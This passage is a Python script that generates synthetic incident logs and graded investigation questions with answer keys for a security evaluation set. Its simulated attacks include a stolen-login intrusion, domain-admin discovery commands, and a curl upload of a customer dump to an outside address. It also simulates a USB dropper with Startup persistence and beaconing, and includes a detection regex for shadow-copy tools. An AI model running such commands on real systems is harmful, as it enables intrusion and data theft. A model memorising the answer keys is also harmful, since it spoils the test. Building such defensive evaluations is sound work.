#!/usr/bin/env python3
"""Write the second evaluation set: four synthetic logs and 24 goals (public: everything is made up).

  python3 tools/make_eval_logs_b.py --out data/eval2

contractor (Tue 2026-10-06, 15:30-20:00), a pump maker. ext-otamm, an outside web developer, works on the web
  shop's server through the SSH gateway bc-gate from 198.51.100.14 and leaves at 17:26. At 18:47 somebody at
  203.0.113.19 logs in with the same name and the right password at the first try, is refused on the payroll
  server, gets on to the ERP database server and on to the Windows server BC-MGMT-01, asks who the domain
  admins are, fetches a customer dump from the ERP server and uploads it to 203.0.113.27.
usb_tool (Thu 2026-10-08, 08:00-12:00), a land surveyor. b.arden starts planreader.exe from a memory stick. It
  puts mapferry.exe and a Startup shortcut on QS-FIELD-2; mapferry.exe calls 198.51.100.77:8443 every six minutes,
  tries ports on the map server without logging in, and is back after the PC's restart.
paper_trail (Wed 2026-10-14, 12:30-17:00), a boat builder. r.haddix of sales copies hull drawings from the file
  server and mould files from a Linux archive server, packs them as "regatta_photos.7z", installs a private
  file-sync program, lets it upload the archive, and deletes the copies.
busy_day (Mon 2026-10-12, 07:30-11:30), a paper mill. Nothing bad: two PCs move to another floor and get new
  addresses, a program is rolled out to all PCs, an admin runs the in-house port check, and the shared files
  move from an old storage server to a new one, copy by copy.

Each folder gets incident.jsonl, goals.json and truth.json (see eval_log.py, which also checks the set).
Deterministic. Addresses are private (10/8) or documentation ranges (RFC 5737); names are made up.
"""
from __future__ import annotations

import argparse
import itertools
import sys
from dataclasses import dataclass, replace
from datetime import datetime, timedelta
from pathlib import Path

from eval_log import EvalLog, Goal, Host, Part, Scenario, lines_where, problems, write

SYSTEM, NETWORK = "NT AUTHORITY\\SYSTEM", "NT AUTHORITY\\NETWORK SERVICE"
S32, PF = r"C:\Windows\System32", r"C:\Program Files"
OFFICE = PF + r"\Microsoft Office\root\Office16"
EXE = {
    "System": "System", "explorer": r"C:\Windows\explorer.exe",
    "netsvcs": S32 + r"\svchost.exe", "dnscache": S32 + r"\svchost.exe",
    **{n: rf"{S32}\{n}.exe" for n in (
        "wininit", "winlogon", "services", "userinit", "cmd", "taskhostw", "curl", "net", "net1", "whoami", "nltest",
        "robocopy", "msiexec", "rdpclip", "logoff", "ping", "nslookup", "backgroundTaskHost", "SearchIndexer",
        "SearchProtocolHost")},
    "powershell": S32 + r"\WindowsPowerShell\v1.0\powershell.exe",
    "ssh": S32 + r"\OpenSSH\ssh.exe", "scp": S32 + r"\OpenSSH\scp.exe",
    "chrome": PF + r"\Google\Chrome\Application\chrome.exe", "firefox": PF + r"\Mozilla Firefox\firefox.exe",
    "edge": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    "outlook": OFFICE + r"\OUTLOOK.EXE", "word": OFFICE + r"\WINWORD.EXE", "excel": OFFICE + r"\EXCEL.EXE",
    "powerpoint": OFFICE + r"\POWERPNT.EXE", "acrobat": PF + r"\Adobe\Acrobat DC\Acrobat\Acrobat.exe",
    "onedrive": PF + r"\Microsoft OneDrive\OneDrive.exe", "winscp": r"C:\Program Files (x86)\WinSCP\WinSCP.exe",
    "putty": PF + r"\PuTTY\putty.exe", "7z": PF + r"\7-Zip\7z.exe", "7zG": PF + r"\7-Zip\7zG.exe",
    "defender": r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26080.9-0\MsMpEng.exe",
}
RUN_AS = {"dnscache": NETWORK, **dict.fromkeys(("System", "netsvcs", "wininit", "winlogon", "services", "defender",
                                                "SearchIndexer", "SearchProtocolHost"), SYSTEM)}
DLLS = [rf"{S32}\{n}.dll" for n in (
    "crypt32", "winhttp", "propsys", "dwmapi", "windowscodecs", "msxml6", "dpapi", "uxtheme")]
APP_DLLS = {"word": OFFICE + r"\mso30win32client.dll", "excel": OFFICE + r"\mso30win32client.dll",
            "outlook": OFFICE + r"\olmapi32.dll", "acrobat": PF + r"\Adobe\Acrobat DC\Acrobat\AcroForm.api.dll",
            "firefox": PF + r"\Mozilla Firefox\nss3.dll", "chrome": PF + r"\Google\Chrome\Application\chrome_elf.dll",
            "edge": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge_elf.dll"}
OPENS = {"docx": "word", "xlsx": "excel", "pptx": "powerpoint", "pdf": "acrobat"}


def sec(s: float) -> timedelta:
    return timedelta(seconds=s)


@dataclass(frozen=True)
class Pc:
    host: Host
    user: str
    docs: tuple[str, ...] = ()                   # names of the documents this person works with
    own: tuple[tuple[str, str, int], ...] = ()   # this desk's own programs: (program, server address, port)

    @property
    def home(self) -> str:
        return "C:\\Users\\" + self.user.split("\\")[1]


class Site:
    """Ordinary activity of one organisation, and short forms for writing events of its PCs. A program is named
    by its key in EXE or `programs`; events go to the instance started last (or one from before the window)."""

    def __init__(self, log: EvalLog, net: str, share: str, web: list[str], update: str, browser: str,
                 programs: dict[str, str]):
        self.log, self.rng, self.web, self.update, self.browser = log, log.rng, web, update, browser
        self.dns, self.mail_server, self.share_server = net + ".5", net + ".8", net + share
        self.exe = {**EXE, **programs}
        self.used: set[tuple[str, int]] = set()       # (host, process id)
        self.n = itertools.count(1)
        self.now: dict[tuple[str, str], tuple] = {}   # (host, program): key of the running instance
        self.owner: dict[tuple, str] = {}
        self.boots: dict[str, int] = {}
        self.doc: dict[tuple, str] = {}

    def at(self, h: int, m: int, s: float = 0) -> datetime:
        return self.log.at(h, m, s + self.rng.random() * 0.9)

    # single events
    def new(self, pc: Pc, app: str, n: int | str) -> tuple:
        """The key of a new instance of a program, with a process id of its own on this host."""
        key = self.now[pc.host.name, app] = (pc.host.name, app, n)
        while (pc.host.name, self.log.pid(key)) in self.used:
            del self.log.pids[key]
        if app == "System":
            self.log.pids[key] = 4
        self.used.add((pc.host.name, self.log.pid(key)))
        return key

    def key(self, pc: Pc, app: str) -> tuple:
        return self.now.get((pc.host.name, app)) or self.new(pc, app, f"before {self.boots.get(pc.host.name, 0)}")

    def who(self, pc: Pc, app: str) -> str:
        return self.owner.get(self.key(pc, app)) or RUN_AS.get(app, pc.user)

    def start(self, t: datetime, pc: Pc, app: str, args: str = "", parent: str = "explorer", user: str = "") -> None:
        image, up, key = self.exe[app], self.key(pc, parent), self.new(pc, app, next(self.n))
        self.owner[key] = user = user or RUN_AS.get(app, pc.user)
        self.log.process(t, pc.host, user, image, f'"{image}" {args}'.strip(), self.exe[parent], key, up)
        for i, dll in enumerate(self.rng.sample(DLLS, self.rng.choice((0, 0, 1, 2)))):
            self.log.dll(t + sec(0.1 + i / 10), pc.host, user, image, dll, key)
        if app in APP_DLLS and self.rng.random() < 0.6:
            self.log.dll(t + sec(0.35), pc.host, user, image, APP_DLLS[app], key)

    def connect(self, t: datetime, pc: Pc, app: str, dst: str, port: int) -> int:
        """Returns the client port."""
        self.log.connect(t, pc.host, self.who(pc, app), self.exe[app], dst, port, self.key(pc, app))
        return int(dict(self.log.items[-1][3])["SourcePort"])

    def file(self, t: datetime, pc: Pc, app: str, path: str) -> None:
        self.log.file(t, pc.host, self.who(pc, app), self.exe[app], path, self.key(pc, app))

    def dll(self, t: datetime, pc: Pc, app: str, path: str, signed: bool = True) -> None:
        self.log.dll(t, pc.host, self.who(pc, app), self.exe[app], path, self.key(pc, app), signed)

    # SSH
    def login(self, t: datetime, server: Host, user: str, ip: str, minutes: float, how: str = "publickey",
              port: int = 0) -> None:
        port, end = port or self.log.port(), t + timedelta(minutes=minutes * self.rng.uniform(1, 1.01))
        self.log.sshd(t, server, f"Accepted {how} for {user} from {ip} port {port} ssh2")
        self.log.sshd(end, server, f"Received disconnect from {ip} port {port}:11: disconnected by user")
        self.log.sshd(end, server, f"Disconnected from user {user} {ip} port {port}")

    def ssh(self, t: datetime, pc: Pc, app: str, args: str, server: Host, user: str, minutes: float,
            how: str = "publickey", parent: str = "explorer") -> None:
        """A session from a PC: the program, its connection and the server's lines, with one client port."""
        self.start(t, pc, app, args, parent)
        port = self.connect(t + sec(0.8), pc, app, server.ip, 22)
        self.login(t + sec(2.4 if how == "publickey" else 8.2), server, user, pc.host.ip, minutes, how, port)

    def times(self, start: datetime, end: datetime, minutes: float, spread: float = 0.1):
        """From start to end, about every so many minutes."""
        while start < end:
            yield start
            start += timedelta(minutes=minutes * self.rng.uniform(1 - spread, 1 + spread))

    def job(self, servers: list[Host], user: str, ip: str, start: datetime, end: datetime, minutes: float) -> None:
        """An automatic job that logs in by key on each server, again and again."""
        for t in self.times(start, end - timedelta(minutes=2), minutes, 0.02):
            for i, server in enumerate(servers):
                self.login(t + sec(7 * i), server, user, ip, self.rng.uniform(0.1, 0.8))

    # people and machines
    def boot(self, t: datetime, pc: Pc) -> None:
        """Power on and log on: every program starts afresh."""
        name = pc.host.name
        self.boots[name] = self.boots.get(name, 0) + 1
        self.now = {k: v for k, v in self.now.items() if k[0] != name}
        self.start(t, pc, "services", parent="wininit")
        self.start(t + sec(2), pc, "netsvcs", "-k netsvcs -p", "services")
        self.start(t + sec(3), pc, "dnscache", "-k NetworkService -p -s Dnscache", "services")
        self.start(t + sec(4), pc, "defender", parent="services")
        self.start(t + sec(31), pc, "userinit", parent="winlogon")
        self.start(t + sec(32), pc, "explorer", parent="userinit")
        self.start(t + sec(44), pc, "onedrive", "/background")
        self.start(t + sec(70), pc, "outlook")

    def use(self, t: datetime, pc: Pc, app: str, args: str = "") -> datetime:
        """Start a program unless it runs. PCs not booted in the window have mail and browser open already."""
        was_open = pc.host.name not in self.boots and app in ("outlook", self.browser, "onedrive")
        if was_open or (pc.host.name, app) in self.now:
            return t
        self.start(t, pc, app, args)
        return t + sec(2)

    def browse(self, t: datetime, pc: Pc) -> None:
        t = self.use(t, pc, self.browser)
        for i in range(self.rng.choice((1, 1, 2))):
            self.connect(t + sec(i * 1.3), pc, self.browser, self.rng.choice(self.web), 443)
        if self.rng.random() < 0.25:
            cache = {"chrome": r"Google\Chrome\User Data\Default\Cache\Cache_Data",
                     "edge": r"Microsoft\Edge\User Data\Default\Cache\Cache_Data",
                     "firefox": r"Mozilla\Firefox\Profiles\k3v9.default-release\cache2\entries"}[self.browser]
            self.file(t + sec(3), pc, self.browser, rf"{pc.home}\AppData\Local\{cache}\f_{self.rng.randrange(16**6):06x}")

    def mail(self, t: datetime, pc: Pc) -> None:
        t = self.use(t, pc, "outlook")
        self.connect(t, pc, "outlook", self.mail_server, 443)
        pdfs = [d for d in pc.docs if d.endswith(".pdf")]
        if pdfs and self.rng.random() < 0.2:  # reads an attachment
            cache = rf"{pc.home}\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook"
            path = rf"{cache}\{self.log.guid()[1:9]}\{self.rng.choice(pdfs)}"
            self.file(t + sec(9), pc, "outlook", path)
            self.start(t + sec(10), pc, "acrobat", f'"{path}"', "outlook")

    def document(self, t: datetime, pc: Pc) -> None:
        name = self.rng.choice([d for d in pc.docs if not d.endswith(".pdf")])
        app = OPENS[name.rsplit(".", 1)[1]]
        if (pc.host.name, app) in self.now and self.rng.random() < 0.6:
            return self.file(t, pc, app, self.doc[self.key(pc, app)])
        self.start(t, pc, app, f'"{pc.home}\\Documents\\{name}"')
        self.doc[self.key(pc, app)] = f"{pc.home}\\Documents\\{name}"

    def resolve(self, t: datetime, pc: Pc) -> None:
        self.connect(t, pc, "dnscache", self.dns, 53)

    def share(self, t: datetime, pc: Pc) -> None:
        if pc.host.ip != self.share_server:
            self.connect(t, pc, "System", self.share_server, 445)

    def system(self, t: datetime, pc: Pc) -> None:
        what = self.rng.randrange(6)
        if what == 0:
            self.start(t, pc, "taskhostw", self.rng.choice(("", "Install", "KEYROAMING")), "netsvcs", SYSTEM)
        elif what == 1:
            self.start(t, pc, "SearchProtocolHost", "Global\\UsGthrFltPipeMssGthrPipe", "SearchIndexer")
        elif what == 2:
            self.connect(t, pc, "defender", self.update, 443)
            self.file(t + sec(4), pc, "defender",
                      r"C:\ProgramData\Microsoft\Windows Defender\Definition Updates\Updates\mpavdlta.vdm")
        elif what == 3:
            self.connect(t, pc, "netsvcs", self.update, 443)
        elif what == 4:
            self.start(t, pc, "backgroundTaskHost", "-ServerName:App.AppXmtcan0h2tfbfy7k9kn8hbxb6dmzz1zh0.mca", "netsvcs")
        else:
            self.file(t, pc, "netsvcs", rf"C:\Windows\Prefetch\{self.rng.choice(('TASKHOSTW', 'DLLHOST', 'CONSENT'))}.EXE-"
                      f"{self.rng.randrange(16**8):08X}.pf")

    def own_program(self, t: datetime, pc: Pc) -> None:
        app, ip, port = self.rng.choice(pc.own)
        self.connect(self.use(t, pc, app), pc, app, ip, port)

    def shell_extension(self, t: datetime, pc: Pc) -> None:
        self.dll(t, pc, "explorer", PF + r"\7-Zip\7-zip.dll", signed=False)

    def cloud(self, t: datetime, pc: Pc) -> None:
        self.connect(self.use(t, pc, "onedrive"), pc, "onedrive", self.web[0], 443)

    def work(self, pc: Pc, start: datetime, end: datetime, every: float = 2.0) -> None:
        """Somebody at the PC."""
        acts = {self.browse: 30, self.mail: 14, self.resolve: 13, self.share: 10, self.document: 14, self.system: 12,
                self.cloud: 5, self.shell_extension: 2, **({self.own_program: 14} if pc.own else {})}
        for t in self.times(start, end, every, 0.8):
            self.rng.choices(list(acts), list(acts.values()))[0](t, pc)

    def idle(self, pc: Pc, start: datetime, end: datetime, every: float = 9.0) -> None:
        """A machine that is on with nobody at it."""
        for t in self.times(start, end, every, 0.6):
            self.rng.choices((self.system, self.resolve, self.share), (6, 3, 1))[0](t, pc)


def has(rows: list[dict], *words: str) -> list[int]:
    return lines_where(rows, lambda line: all(w in line for w in words))


def contractor(seed: int = 61) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 6))
    end = log.at(19, 59)
    gate, shop = Host("bc-gate", "10.60.2.10"), Host("bc-shop", "10.60.2.21")
    erp, pay = Host("bc-erp", "10.60.2.31"), Host("bc-pay", "10.60.2.41")
    site = Site(log, "10.60.2", ".60", ["198.51.100.40", "198.51.100.44", "198.51.100.47", "198.51.100.52", "198.51.100.61",
                                        "203.0.113.12", "203.0.113.30"], "198.51.100.33", "chrome", {
        "orderwell": PF + r"\Orderwell\orderwell.exe"})
    at = site.at
    orders = (("orderwell", shop.ip, 443),)
    oakes = Pc(Host("BC-DESK-12", "10.60.5.112"), "BRINDLE\\f.oakes", (
        "Order_backlog_wk41.xlsx", "Dealer_letter_autumn.docx", "Freight_rates.xlsx", "Quote_4471.pdf",
        "Dealer_terms.pdf", "Order_5520.pdf"), orders)
    varga = Pc(Host("BC-DESK-19", "10.60.5.119"), "BRINDLE\\n.varga", (
        "Patch_calendar.xlsx", "Server_room_notes.docx", "UPS_manual.pdf", "Certificate_renewal.pdf", "Rack_layout.pdf"))
    ruud = Pc(Host("BC-DESK-27", "10.60.5.127"), "BRINDLE\\h.ruud", (  # the support line is open until eight
        "Support_shift_log.xlsx", "Returns_form.docx", "Spare_parts_list.xlsx", "Pump_P30_manual.pdf",
        "Complaint_118.pdf", "Warranty_terms.pdf"), orders)
    mgmt = Pc(Host("BC-MGMT-01", "10.60.4.15"), SYSTEM)

    site.work(oakes, at(15, 31), at(17, 22), 1.6)
    site.idle(oakes, at(17, 25), end)
    site.work(varga, at(15, 30, 20), at(17, 48), 1.8)
    site.idle(varga, at(17, 52), end)
    site.work(ruud, at(15, 32), end, 1.8)
    site.idle(mgmt, at(15, 33), end, 6)
    for t in site.times(at(15, 35), end - sec(60), 15, 0.01):  # the service check on BC-MGMT-01
        site.start(t, mgmt, "powershell", r"-NoProfile -File C:\Ops\Watch\check-services.ps1", "netsvcs",
                   "BRINDLE\\svc-watch")
        site.connect(t + sec(2), mgmt, "powershell", erp.ip, 5432)
        site.start(t + sec(3), mgmt, "curl", f"-s -o NUL https://{shop.ip}/health", "powershell", "BRINDLE\\svc-watch")
        site.connect(t + sec(3.4), mgmt, "curl", shop.ip, 443)
    site.job([erp], "shopsync", shop.ip, at(15, 38, 11), end, 15)  # the shop's orders go to the ERP system
    site.job([gate, shop, erp, pay], "cfgpush", "10.60.2.70", at(15, 50, 5), end, 60)

    # n.varga (IT) on the servers, in working hours
    site.ssh(at(15, 46, 30), varga, "putty", "-load bc-shop", shop, "nvarga", 13)
    site.start(at(16, 4, 12), varga, "cmd")
    site.start(at(16, 4, 20), varga, "ping", shop.ip, "cmd")
    site.start(at(16, 4, 51), varga, "nslookup", "shop.brindlecote.example", "cmd")
    site.start(at(16, 31, 2), varga, "winscp", "nvarga@bc-shop")
    port = site.connect(at(16, 31, 4), varga, "winscp", shop.ip, 22)
    log.sshd(at(16, 31, 9), shop, f"Failed password for nvarga from {varga.host.ip} port {port} ssh2")
    site.login(at(16, 31, 17), shop, "nvarga", varga.host.ip, 6, "password", port)
    site.ssh(at(17, 3, 40), varga, "putty", "-load bc-erp", erp, "nvarga", 21)
    site.ssh(at(17, 31, 5), varga, "putty", "-load bc-pay", pay, "nvarga", 9)
    # d.fenn, who looks after the shop's texts, works from home
    for h, m, long in ((15, 52, 71), (18, 19, 48)):
        site.login(at(h, m, 8), gate, "dfenn", "198.51.100.38", long)
        site.login(at(h, m, 49), shop, "dfenn", gate.ip, long - 2.3)

    # the contractor's own two sessions
    usual, thief = "198.51.100.14", "203.0.113.19"
    for h, m, long in ((15, 34, 48), (16, 48, 38)):
        site.login(at(h, m, 5), gate, "ext-otamm", usual, long, "password")
        site.login(at(h, m, 52), shop, "ext-otamm", gate.ip, long - 2.2)
    # and somebody else with his password
    site.login(at(18, 47, 12), gate, "ext-otamm", thief, 49.5, "password")
    for s in (3, 11, 20):
        port = log.port()
        log.sshd(at(18, 50, s), pay, f"Invalid user ext-otamm from {gate.ip} port {port}")
        log.sshd(at(18, 50, s + 4), pay, f"Failed password for invalid user ext-otamm from {gate.ip} port {port} ssh2")
    site.login(at(18, 53, 41), erp, "ext-otamm", gate.ip, 9, "password")
    ext = replace(mgmt, user="BRINDLE\\ext-otamm")
    t = at(19, 6, 18)
    site.start(t, ext, "rdpclip", parent="netsvcs")
    site.start(t + sec(1.1), ext, "userinit", parent="winlogon")
    site.start(t + sec(1.9), ext, "explorer", parent="userinit")
    site.start(at(19, 8, 2), ext, "cmd")
    site.start(at(19, 8, 15), ext, "whoami", "/groups", "cmd")
    t = at(19, 9, 1)
    site.start(t, ext, "net", 'group "Domain Admins" /domain', "cmd")
    site.start(t + sec(0.2), ext, "net1", 'group "Domain Admins" /domain', "net")
    site.start(at(19, 9, 48), ext, "nltest", "/dclist:brindle", "cmd")
    dump = "erp_customers_1006.sql.gz"
    t = at(19, 19, 30)
    site.start(t, ext, "scp", rf"ext-otamm@{erp.ip}:/var/backups/erp/{dump} {ext.home}\Documents\{dump}", "cmd")
    site.ssh(t + sec(0.3), ext, "ssh",
             f'-x -oPermitLocalCommand=no -l ext-otamm -- {erp.ip} "scp -f /var/backups/erp/{dump}"',
             erp, "ext-otamm", 1.1, "password", "scp")
    site.file(t + sec(10.5), ext, "scp", rf"{ext.home}\Documents\{dump}")
    t = at(19, 26, 55)
    site.start(t, ext, "curl", rf"-k -T {ext.home}\Documents\{dump} https://203.0.113.27/in/", "cmd")
    site.connect(t + sec(0.6), ext, "curl", "203.0.113.27", 443)
    site.start(at(19, 35, 10), ext, "logoff", parent="cmd")

    rows = log.rows()
    win = "User=BRINDLE\\ext-otamm"
    parts = {
        "usual_logins": Part(has(rows, "bc-gate", f"Accepted password for ext-otamm from {usual} "), [usual]),
        "entry": Part(has(rows, "bc-gate", f"Accepted password for ext-otamm from {thief} "), [thief]),
        "refused": Part(has(rows, "bc-pay", "Failed password for invalid user ext-otamm"), ["bc-pay"]),
        "erp_login": Part(has(rows, "bc-erp", f"Accepted password for ext-otamm from {gate.ip} "), ["bc-erp"]),
        "desktop": Part(has(rows, "EventID=1 ", win), ["BC-MGMT-01"]),
        "lookups": Part(has(rows, win, "Domain Admins"), ["Domain Admins"]),
        "fetch": Part(has(rows, win, dump, "\\scp.exe"), ["scp.exe"]),
        "upload": Part(has(rows, win, "203.0.113.27"), ["203.0.113.27"]),
    }
    goals = [
        Goal("contractor_origin", "value", "Where did ext-otamm connect from today? I want to know if it was the same "
             "person all along.",
             "Until 17:26 from 198.51.100.14 (two sessions on bc-gate, 15:34 and 16:48); at 18:47 from 203.0.113.19, with "
             "the right password at the first try. The second address does not fit: probably somebody else with his "
             "password.",
             ["usual_logins", "entry"], "ext-otamm"),
        Goal("contractor_dump", "value", f"{dump} was found in a user's profile. How did it get there, and did it go any "
             f"further?",
             "On BC-MGMT-01 at 19:19 ext-otamm copied it with scp.exe from the ERP server 10.60.2.31 (/var/backups/erp) "
             "into his Documents, and at 19:26 uploaded it with curl.exe to 203.0.113.27 on port 443.",
             ["fetch", "upload"], dump),
        Goal("contractor_lookups", "open", "Did anybody try to find out who our administrators are?",
             "Yes: ext-otamm on BC-MGMT-01, 19:09: net group \"Domain Admins\" /domain (and whoami /groups, nltest "
             "/dclist).",
             ["lookups"]),
        Goal("contractor_refused", "open", "Is there a server that kept someone out this evening? Who was it, and from "
             "where?",
             "bc-pay refused ext-otamm three times at 18:50 (no such user there); the attempts came from 10.60.2.10, the "
             "gateway bc-gate.", ["refused"]),
        Goal("contractor_reach", "cross", "An outsider got in through the gateway at around a quarter to seven. Trace how "
             "far they came: which machines behind it did they actually get on to?",
             "From bc-gate (ext-otamm, 203.0.113.19, 18:47) to the ERP server bc-erp at 18:53, and to a desktop on the "
             "Windows server BC-MGMT-01 at 19:06, from which bc-erp was used again at 19:19. The payroll server bc-pay "
             "refused them.",
             ["erp_login", "desktop"]),
        Goal("contractor_tip", "none", "A partner company warns us about 203.0.113.91. Any contact with it on our side?",
             "No: the address appears nowhere between 15:30 and 20:00.", [], "203.0.113.91",
             [r"203\.0\.113\.91(?!\d)"], ["203.0.113.91", "partner"]),
    ]
    return Scenario("contractor", "An outsider uses the contractor ext-otamm's password from 203.0.113.19 at 18:47, reaches "
                    "bc-erp and BC-MGMT-01, looks up the domain admins, and uploads a customer dump to 203.0.113.27.",
                    ("2026-10-06 15:30", "2026-10-06 20:00"), rows, parts, goals)


def usb_tool(seed: int = 62) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 8))
    end = log.at(11, 59)
    maps, intra = Host("qs-maps", "10.64.3.12"), Host("qs-intra", "10.64.3.18")
    site = Site(log, "10.64.3", ".20", ["198.51.100.66", "198.51.100.71", "198.51.100.84", "198.51.100.90", "198.51.100.103",
                                        "198.51.100.118", "203.0.113.36", "203.0.113.52"], "198.51.100.97", "edge", {
        "stakebook": PF + r"\Stakebook\stakebook.exe", "plotwise": PF + r"\Plotwise\plotwise.exe",
        "irfanview": PF + r"\IrfanView\i_view64.exe", "planreader": r"E:\SITE_PLANS\planreader.exe",
        "mapferry": r"C:\ProgramData\MapFerry\mapferry.exe"})
    at = site.at
    book = (("stakebook", maps.ip, 8443),)
    arden = Pc(Host("QS-FIELD-2", "10.64.8.22"), "QUILLON\\b.arden", (
        "Dunmere_field_notes.docx", "Control_points.xlsx", "Mileage_october.xlsx", "Access_permit.pdf",
        "Parking_map.pdf", "Weather_week41.pdf"), book)
    castell = Pc(Host("QS-OFFICE-5", "10.64.8.35"), "QUILLON\\y.castell", (
        "Council_meeting.pptx", "Invoices_open.xlsx", "Tender_reply.docx", "Tender_terms.pdf", "Invoice_3316.pdf",
        "Council_agenda.pdf"))
    imhof = Pc(Host("QS-DRAW-1", "10.64.8.41"), "QUILLON\\g.imhof", (
        "Drawing_list.xlsx", "Plot_settings.docx", "Title_sheet.pdf", "Plotter_offer.pdf", "Symbols_2026.pdf"), book)

    site.boot(at(8, 14, 20), castell)
    site.work(castell, at(8, 17), end, 2.2)
    site.start(at(10, 20, 11), castell, "powerpoint", rf'"{castell.home}\Documents\Council_meeting.pptx"')
    site.file(at(10, 21, 40), castell, "powerpoint", r"E:\Council_meeting.pptx")  # takes it along on a stick
    site.boot(at(8, 31, 5), imhof)
    site.work(imhof, at(8, 34), end, 2.2)
    t = at(8, 52)
    site.start(t, imhof, "plotwise", r'"C:\Projects\Dunmere\contours.dwg"')
    site.dll(t + sec(0.7), imhof, "plotwise", PF + r"\Plotwise\plugins\contour.dll", signed=False)
    for m in (9, 33, 58, 95, 141, 170):
        site.file(at(8, 52 + m, 7 * m % 60), imhof, "plotwise", r"C:\Projects\Dunmere\contours.dwg")
    site.start(at(9, 12, 10), imhof, "irfanview", r'"F:\DCIM\100MEDIA\DSC_0412.JPG"')  # pictures from a camera card
    for k in range(8):
        site.file(at(9, 14, 3 + 2 * k), imhof, "explorer", rf"C:\Projects\Dunmere\photos\DSC_04{12 + k}.JPG")
    site.ssh(at(9, 51, 30), imhof, "winscp", "gimhof@qs-maps", maps, "gimhof", 12)

    for t in site.times(at(8, 2), end, 10, 0.01):  # the monitor looks whether qs-intra answers
        log.sshd(t, intra, f"Connection closed by 10.64.3.90 port {log.port()} [preauth]")
    site.job([maps], "tilebuild", intra.ip, at(8, 9, 40), end, 20)
    site.job([maps, intra], "cfgsync", "10.64.3.70", at(8, 25, 10), end, 60)
    for server, h, m, long in ((maps, 8, 47, 16), (intra, 9, 24, 7), (maps, 10, 36, 22), (intra, 11, 8, 12)):
        site.login(at(h, m, 5 * long % 60), server, "mwestby", "10.64.8.50", long)

    # QS-FIELD-2 until its restart
    site.boot(at(8, 6, 12), arden)
    site.work(arden, at(8, 9), at(10, 46), 1.9)
    site.ssh(at(8, 41, 15), arden, "winscp", "barden@qs-maps", maps, "barden", 11, "password")
    site.start(at(9, 33, 50), arden, "acrobat", r'"E:\SITE_PLANS\Dunmere_north.pdf"')
    t = at(9, 36, 18)
    site.start(t, arden, "planreader")
    site.dll(t + sec(0.5), arden, "planreader", r"E:\SITE_PLANS\prcore.dll", signed=False)
    startup = arden.home + r"\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
    for s, path in ((6, r"C:\ProgramData\MapFerry\mapferry.exe"), (6.4, r"C:\ProgramData\MapFerry\mapferry.cfg"),
                    (8, startup + r"\MapFerry.lnk")):
        site.file(t + sec(s), arden, "planreader", path)
    site.start(t + sec(11), arden, "mapferry", "--quiet", "planreader")

    def mapferry(start: datetime, stop: datetime, knock: datetime) -> None:
        for t in site.times(start, stop, 6, 0.02):
            site.connect(t, arden, "mapferry", "198.51.100.77", 8443)
        for k, port in enumerate((22, 445, 22, 5432, 22)):
            t = knock + sec(4 * k)
            client = site.connect(t, arden, "mapferry", maps.ip, port)
            if port == 22:
                log.sshd(t + sec(1.1), maps, f"Connection closed by {arden.host.ip} port {client} [preauth]")

    mapferry(t + sec(13), log.at(10, 47), at(9, 41, 5))
    # and after it
    t = at(10, 52, 4)
    site.boot(t, arden)
    site.start(t + sec(52), arden, "mapferry", "--quiet")
    mapferry(t + sec(55), end, at(11, 14, 30))
    site.work(arden, at(10, 55), end, 1.9)
    site.ssh(at(11, 31, 20), arden, "winscp", "barden@qs-maps", maps, "barden", 9, "password")

    rows = log.rows()
    parts = {
        "stick": Part(has(rows, "EventID=1 ", "Image=E:\\SITE_PLANS\\planreader.exe CommandLine"), ["planreader.exe"]),
        "drop": Part(has(rows, "EventID=11 ", "TargetFilename=C:\\ProgramData\\MapFerry\\mapferry.exe"), ["planreader.exe"]),
        "shortcut": Part(has(rows, "EventID=11 ", "MapFerry.lnk"), ["MapFerry.lnk"]),
        "again": Part(has(rows, "EventID=1 ", "Image=C:\\ProgramData\\MapFerry\\mapferry.exe",
                          "ParentImage=C:\\Windows\\explorer.exe"), ["mapferry.exe"]),
        "calls": Part(has(rows, "EventID=3 ", "DestinationIp=198.51.100.77 "), ["mapferry.exe"]),
        "hang_ups": Part(has(rows, "qs-maps", "Connection closed by 10.64.8.22 "), ["10.64.8.22"]),
        "knocks": Part(has(rows, "mapferry.exe", "DestinationIp=10.64.3.12 DestinationPort=22"), ["mapferry.exe"]),
    }
    goals = [
        Goal("usb_address", "value", "198.51.100.77 turned up in the firewall report. Which program of ours talks to it, "
             "and is there a rhythm to it?",
             "mapferry.exe (C:\\ProgramData\\MapFerry) on QS-FIELD-2, user b.arden, on port 8443 about every six minutes "
             "since 09:36; only the PC's restart made a longer gap (10:42 to 10:53).", ["calls"], "198.51.100.77"),
        Goal("usb_mapferry", "value", "What is mapferry.exe, and how did it end up on that PC?",
             "It was written to C:\\ProgramData\\MapFerry on QS-FIELD-2 at 09:36 by planreader.exe, which b.arden had "
             "started from the removable drive E:; planreader.exe also started it.", ["drop"], "mapferry.exe"),
        Goal("usb_stick", "open", "Has anyone started software straight from a memory stick or another external drive?",
             "Yes: b.arden on QS-FIELD-2 started E:\\SITE_PLANS\\planreader.exe at 09:36. The other uses of such drives "
             "were only documents and camera pictures.", ["stick"]),
        Goal("usb_restart", "open", "One PC went through a restart halfway through the morning. Did something unwelcome "
             "come back up with it, and what makes it do that?",
             "Yes: on QS-FIELD-2 mapferry.exe was running again at 10:52-10:53, started by explorer.exe at logon because "
             "planreader.exe had put MapFerry.lnk in b.arden's Startup folder at 09:36.", ["again", "shortcut"]),
        Goal("usb_map_server", "cross", "Our map server has had a few SSH connections that hung up before anybody logged "
             "in. Who or what is behind them?",
             "They came from 10.64.8.22, which is QS-FIELD-2, at 09:41 and 11:14 (three each time); the program that made "
             "them is mapferry.exe, which also tried ports 445 and 5432 there.", ["hang_ups", "knocks"]),
        Goal("usb_backups", "none", "Can you confirm that nothing on the PCs went after the restore points or the backup "
             "copies?",
             "Nothing of the kind: no process start or file event touches shadow copies, restore points or backups.", [], "",
             [r"vssadmin|wbadmin|bcdedit|diskshadow|shadow_?copy|wmic|reagentc|Checkpoint-Computer|ComputerRestore",
              r"backup|\.(bak|bkf|vhdx?|tib)\b"], ["backup", "restore", "shadow"]),
    ]
    return Scenario("usb_tool", "b.arden starts planreader.exe from a memory stick on QS-FIELD-2; it installs mapferry.exe "
